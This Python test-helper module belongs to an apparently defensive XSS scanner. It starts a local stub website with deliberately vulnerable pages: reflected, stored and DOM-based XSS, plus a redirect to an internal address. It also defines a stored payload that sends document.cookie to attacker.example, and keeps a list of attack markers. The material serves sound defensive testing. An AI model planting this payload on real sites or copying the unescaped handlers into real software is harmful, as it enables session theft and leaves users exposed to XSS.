"""
Shared test helpers: import paths, PASS/FAIL recording, and a STUB WEBSITE.

The stub website exists only for the tests (it is not part of XSS Shield and is never started by
the product). It serves fixed pages over real HTTP on a free local port, so the scanner and the
passive monitor can be tested end to end without the internet, and it records every request it
receives, so the tests can prove that no attack is ever sent. While a test
runs, its address is added to config.SCAN_ALLOWLIST, the same way a local test app is allowed.
"""
import logging
import os
import sys
import threading
import time
from html import escape

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, os.path.join(ROOT, "backend"))
logging.getLogger("werkzeug").setLevel(logging.ERROR)

import config                                          # noqa: E402  (also makes the console UTF-8 safe)
import tempfile                                        # noqa: E402
# Scans made by the tests go to a temporary history file, never into your real logs/scan_log.json
config.SCAN_LOG = os.path.join(tempfile.mkdtemp(prefix="xss_shield_test_"), "scan_log.json")
from flask import Flask, make_response, redirect, request   # noqa: E402
from werkzeug.serving import make_server               # noqa: E402

# ---------------- PASS / FAIL ----------------
results = []


def case(name, ok, info=""):
    results.append(bool(ok))
    print(f"{'PASS' if ok else 'FAIL'}  {name}{'' if ok else '   -> ' + str(info)}")
    return bool(ok)


def finish():
    print(f"\n{sum(results)}/{len(results)} passed")
    sys.exit(0 if all(results) else 1)


# ---------------- stub website (test fixture) ----------------
PAGE = "<!doctype html><html><head><title>Test page</title></head><body>{}</body></html>"
STORED_ATTACK = "<img src=x onerror=\"fetch('http://attacker.example/?c='+document.cookie)\">"
NONCE = "r4nd0mN0nce"


def _stub_app(port, received):
    app = Flask("stub_site")
    app.before_request(lambda: received.append(request.full_path))     # every request the stub receives
    other = f"http://127.0.0.1:{port}"                 # same server, different origin
    qs = lambda: request.query_string.decode()         # noqa: E731

    @app.get("/")
    def reflected():                                   # input echoed WITHOUT escaping (Reflected XSS)
        return PAGE.format(f'<form><input name="q"></form><p>Results for: {request.args.get("q", "")}</p>')

    @app.get("/safe")
    def escaped():                                     # input echoed escaped (not exploitable)
        return PAGE.format(f'<form><input name="q"></form><p>Results for: {escape(request.args.get("q", ""))}</p>')

    @app.get("/stored")
    def stored():                                      # a saved comment containing an attack (Stored XSS)
        return PAGE.format(f"<div>Great phone.</div><div>Love it! {STORED_ATTACK}</div>")

    @app.get("/normal")
    def normal():                                      # the site's own inline scripts and handlers, no attack
        return PAGE.format("""<button onclick="toggleMenu()">Menu</button><p>&copy; <span id="year"></span></p>
<script>
  window.dataLayer = window.dataLayer || [];
  function gtag(){ dataLayer.push(arguments); }
  function toggleMenu(){ document.body.classList.toggle('menu-open'); }
  document.getElementById('year').textContent = new Date().getFullYear();
</script>""")

    @app.get("/dom")
    def dom():                                         # the page's own script writes the # part (DOM-based XSS)
        return PAGE.format("""<p id="greet">Welcome!</p><script>
  var name = decodeURIComponent(location.hash.slice(1));
  if (name) document.getElementById("greet").innerHTML = "Welcome, " + name;
</script>""")

    @app.get("/secure")
    def secure():                                      # well protected: nonce CSP, safe cookie, SRI
        r = make_response(PAGE.format(f"""<script nonce="{NONCE}">document.title = "Settings";</script>
<script src="https://cdn.example.com/lib.js" integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC" crossorigin="anonymous"></script>"""))
        r.headers["Content-Security-Policy"] = f"default-src 'self'; script-src 'nonce-{NONCE}' https://cdn.example.com"
        r.headers["Strict-Transport-Security"] = "max-age=31536000; includeSubDomains"
        r.set_cookie("session", "abc123", secure=True, httponly=True, samesite="Lax")
        return r

    @app.get("/weak")
    def weak():                                        # weakly protected: no CSP, readable cookie, no SRI, risky script
        r = make_response(PAGE.format("""<p id="msg">Hello</p><script src="https://cdn.example.com/widget.js"></script>
<script>
  var ref = location.hash.slice(1);
  document.getElementById("msg").innerHTML = ref;
</script>"""))
        r.set_cookie("session", "abc123")
        return r

    @app.get("/go-around")
    def go_around():                                   # leaves the origin and comes back
        return redirect(f"{other}/bounce?{qs()}")

    @app.get("/bounce")
    def bounce():
        return redirect(f"http://localhost:{port}/?{qs()}")

    @app.get("/go-internal")
    def go_internal():                                 # redirect to an internal address (SSRF)
        return redirect("http://127.0.0.1:5000/health")

    @app.get("/.well-known/security.txt")
    def security_txt():
        r = make_response("Contact: mailto:security@stub-site.example\nExpires: 2027-12-31T23:59:59Z\n")
        r.headers["Content-Type"] = "text/plain; charset=utf-8"
        return r

    return app


ATTACK_MARKS = ("<", ">", "%3c", "%3e", "%253c", "script", "onerror", "onload", "javascript:")


class StubSite:
    """with StubSite() as site:  site.url -> "http://localhost:<free port>" (allowed while the block runs).
    site.received lists every request it got; site.got_attack() says whether any of them carried code."""

    def got_attack(self):
        return [r for r in self.received if any(m in r.lower() for m in ATTACK_MARKS)]

    def __enter__(self):
        self.server = make_server("localhost", 0, None, threaded=True)
        self.port = self.server.server_port
        self.received = []                                  # paths + queries the website received
        self.server.app = _stub_app(self.port, self.received)
        self.url = f"http://localhost:{self.port}"
        self.hosts = {f"localhost:{self.port}", f"127.0.0.1:{self.port}"}
        config.SCAN_ALLOWLIST.update(self.hosts)
        threading.Thread(target=self.server.serve_forever, daemon=True).start()
        return self

    def __exit__(self, *exc):
        self.server.shutdown()
        config.SCAN_ALLOWLIST.difference_update(self.hosts)


# ---------------- access-log lines ----------------
def log_line(path, ua="Mozilla/5.0 (Windows NT 10.0) Chrome/130.0", ip="203.0.113.7", status=200, ts=None):
    """One access-log line in the Apache/Nginx "combined" format."""
    when = time.strftime("%d/%b/%Y:%H:%M:%S +0000", time.gmtime(ts or time.time()))
    return f'{ip} - - [{when}] "GET {path} HTTP/1.1" {status} 512 "-" "{ua}"'
